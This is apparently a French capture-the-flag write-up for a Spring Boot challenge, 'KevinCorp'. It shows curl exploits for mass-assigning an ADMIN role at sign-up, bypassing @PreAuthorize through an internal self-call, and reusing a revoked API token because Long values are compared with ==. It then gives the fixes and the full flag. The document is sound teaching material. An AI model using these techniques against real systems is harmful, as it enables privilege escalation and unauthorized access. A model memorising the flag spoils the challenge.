# KevinCorp

> Après le Go et le Rust, Kevin veut du sérieux : Java et Spring Boot, « comme les banques ». Voici le code source de KevinCorp, l'intranet du crew. Le stagiaire est formel : Spring Security s'occupe de tout.
>
> Le flag a été découpé en trois morceaux.

Une API Spring Boot 3.5 protégée par Spring Security : HTTP Basic, ou un jeton d'API dans l'en-tête `X-Api-Token`. Le code source est fourni. Spring Security fait ce qu'on lui demande, mais les trois morceaux du flag sont derrière trois erreurs de l'application.

## Morceau 1 : l'inscription

`/api/inscription` désérialise directement le JSON dans l'entité `Utilisateur` (« c'est plus simple »), qui a un champ `role` :

```java
public ResponseEntity<?> inscription(@RequestBody Utilisateur u) {
    ...
    if (u.getRole() == null) {
        u.setRole(Role.EMPLOYE); // rôle par défaut
    }
```

Le rôle par défaut n'est appliqué que si le client n'en envoie pas (mass assignment) :

```console
$ curl -s http://<instance>/api/inscription -H 'Content-Type: application/json' \
    -d '{"pseudo":"moi","motDePasse":"x","role":"ADMIN"}'
{"pseudo":"moi","role":"ADMIN"}
$ curl -s -u moi:x http://<instance>/api/admin/tableau-de-bord
{"message":"bienvenu dans l'espace admin. IUTCTF{r0l3_4u_ch01x_", "incidents":[{"jeton":"kc_…","id":4242,"statut":"RÉVOQUÉ ✅ (liste de révocation : [1, 4242])", ...}], ...}
```

Le tableau de bord affiche aussi le jeton d'API de Kevin, « révoqué » : il servira au morceau 3.

## Morceau 2 : la compta

`exporterCompta()` est protégée par `@PreAuthorize("authentication.name == 'kevin'")`, mais le résumé détaillé l'appelle depuis la même classe :

```java
public Map<String, Object> resume(boolean detaille) {
    if (detaille) {
        return Map.of("lignes", exporterCompta());
    }
```

Spring applique `@PreAuthorize` avec un **proxy** placé autour du bean. Un appel interne (`this.exporterCompta()`) ne passe pas par le proxy : la vérification n'a jamais lieu. N'importe quel compte suffit :

```console
$ curl -s -u moi:x 'http://<instance>/api/compta/resume?detaille=true'
{"lignes":[..., "Note confidentielle : pr0xy_c0nt0urn3_"]}
```

`/api/compta/export`, qui passe par le proxy, renvoie bien une 403.

## Morceau 3 : le jeton révoqué

Le jeton de Kevin (id 4242) est dans la liste de révocation, mais la comparaison se fait avec `==` sur des `Long` :

```java
public boolean estRevoque(Long id) {
    for (Long revoque : revoques) {
        if (revoque == id) {
```

`==` compare les **références** des objets. `Long.valueOf` ne renvoie le même objet que pour les valeurs du cache, de -128 à 127. Le jeton de test n°1 est donc bien révoqué (le test du stagiaire passe), mais pour 4242, la liste et le jeton contiennent deux objets `Long` différents : jamais égaux, donc jamais révoqués.

```console
$ curl -s -H 'X-Api-Token: kc_…' http://<instance>/api/coffre
{"contenu":"l0ng_c0mp4r3_4v3c_3g4l}"}
```

## Script

[`solve/solve.py`](solve/solve.py) (bibliothèque standard uniquement) enchaîne les trois étapes :

```console
$ python3 solve.py http://<instance>
morceau 1 : IUTCTF{r0l3_4u_ch01x_
morceau 2 : pr0xy_c0nt0urn3_
morceau 3 : l0ng_c0mp4r3_4v3c_3g4l}
IUTCTF{r0l3_4u_ch01x_pr0xy_c0nt0urn3_l0ng_c0mp4r3_4v3c_3g4l}
```

## Correction

- Utiliser un DTO d'inscription sans champ `role`, et toujours fixer le rôle côté serveur.
- Mettre la vérification sur la méthode appelée depuis l'extérieur (`resume`), ou déplacer `exporterCompta()` dans un autre bean pour que l'appel passe par le proxy.
- Comparer avec `equals()` (ou utiliser un `Set<Long>` / des `long` primitifs).

## Flag

`IUTCTF{r0l3_4u_ch01x_pr0xy_c0nt0urn3_l0ng_c0mp4r3_4v3c_3g4l}`
